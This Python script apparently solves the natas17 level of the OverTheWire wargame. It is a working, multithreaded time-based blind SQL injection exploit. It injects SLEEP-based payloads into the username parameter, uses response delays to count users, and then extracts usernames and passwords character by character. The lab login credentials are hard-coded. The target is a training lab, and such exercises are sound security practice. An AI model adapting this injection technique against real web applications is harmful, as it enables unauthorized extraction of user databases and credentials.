import requests
import string
from statistics import median
from itertools import product, compress
from multiprocessing.pool import ThreadPool
from time import time
from math import floor
import toml

def fetch(args):
    payload, id = args
    url = f'http://natas17.natas.labs.overthewire.org/'
    t1 = time()
    response = requests.get(
        url,
        auth=('natas17', 'EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC'),
        params={'username': f'" OR {payload} -- '}
    )
    t2 = time()
    return t2 - t1, id

def foo(payload_format, expected_count = None, time_wating = 5):
    d = {}
    result = d['stages'] = []

    while True:
        search = string.ascii_letters + string.digits
        if len(result) > 0:
            search = [ s[0] + s[1] for s in product(result, search) ]

        payloads = [
            (payload_format.format(s, time_wating), s)
            for s
            in search
        ]
        with ThreadPool(200) as pool:
           current = pool.map(fetch, payloads)

        if len(current) == 0:
           break

        only_result = [
            result
            for (time, result)
            in current
            if time > time_wating
        ]

        if len(result) > len(only_result):
            check_list = [ elem[:-1] for elem in only_result ]
            diff = list(set(result) - set(check_list))
            result = only_result + diff
        else:
            result = only_result

        print(result)
        d['stages'].append(result.copy())

        if len(only_result) == 0:
            break

    if expected_count:
        assert(len(result) == expected_count)
    result.sort()
    d['final'] = result.copy()

    return d

with open('17-db.toml', 'r') as f:
    db = toml.load(f)

if 'times' not in db.keys():
    print('[*] getting expected users')

    db['times'] = {}
    times = range(1, 8 + 1)
    payloads = [ (f'0 = SLEEP({i})', i) for i in times ]

    with ThreadPool(200) as pool:
        delta_times = pool.map(fetch, payloads)

    db['times']['median_times'] = [ delta / i for (delta, i) in delta_times ]

    db['times']['users_count'] = floor(median(db['times']['median_times']))
else:
    print('[*] skipping expected users')

if 'users' not in db.keys():
    assert('times' in db.keys())

    print('[*] getting users')
    n = db['times']['users_count']
    db['users'] = foo(
        'username LIKE BINARY "{}%" AND 0 = SLEEP({})',
        expected_count=n,
    )
else:
    print('[*] skipping users')

if 'pass' not in db.keys():
    assert('times' in db.keys() and 'users' in db.keys())
    print('[*] getting passwords')

    db['pass'] = {}

    for user in db['users']['final']:
        print(f'[*] getting password for `{user}` user')
        db['pass'][user] = foo(
            f'username = "{user}"' + 'AND password LIKE BINARY "{}%" AND 0 = SLEEP({})',
            expected_count=1,
        )
else:
    print('[*] skipping passwords')

with open('17-db.toml', 'w') as f:
    toml.dump(db, f)
